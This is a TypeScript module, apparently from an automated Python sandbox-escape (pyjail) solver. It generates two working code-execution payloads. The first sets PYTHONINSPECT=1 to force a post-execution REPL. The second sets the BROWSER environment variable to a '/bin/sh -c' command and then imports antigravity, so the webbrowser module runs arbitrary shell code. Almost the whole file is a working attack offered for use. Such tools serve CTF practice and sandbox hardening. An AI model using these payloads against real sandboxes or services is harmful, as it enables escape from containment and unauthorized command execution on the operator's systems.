import type { LimitationState } from '../../../types';
import type { ChainResult } from '../types';
import type { SolverStrategy } from './types';
import { chainToResult } from './types';

/**
 * Environment manipulation strategy — uses Python's os.environ to set
 * environment variables that alter Python's runtime behavior, enabling
 * code execution or file disclosure.
 *
 * Payloads produced:
 * - PYTHONINSPECT=1 — forces Python interactive mode after script execution
 * - BROWSER=command + antigravity — hijacks the webbrowser module to run
 *   a shell command when antigravity is imported
 */
export class EnvManipStrategy implements SolverStrategy {
  name = 'EnvManip';
  description = 'Python environment manipulation for code execution via PYTHONINSPECT and BROWSER/antigravity';

  solve(code: string, _limitations: LimitationState): ChainResult[] {
    const results: ChainResult[] = [];

    // PYTHONINSPECT: forces Python into interactive mode after execution,
    // giving the user a REPL regardless of sandbox restrictions
    results.push(chainToResult({
      payload: "__import__('os').environ.__setitem__('PYTHONINSPECT', '1')",
      technique: 'Env Manip: PYTHONINSPECT=1 (post-exec REPL)',
    }));

    // BROWSER + antigravity: set the BROWSER env var to a shell command,
    // then import antigravity which triggers webbrowser.open(),
    // executing our command instead of opening a browser
    const escapedCode = code.replace(/'/g, "'\\''");
    results.push(chainToResult({
      payload: `__import__('os').environ.__setitem__('BROWSER', '/bin/sh -c "${escapedCode}" #%s');__import__('antigravity')`,
      technique: 'Env Manip: BROWSER + antigravity RCE',
    }));

    return results;
  }
}
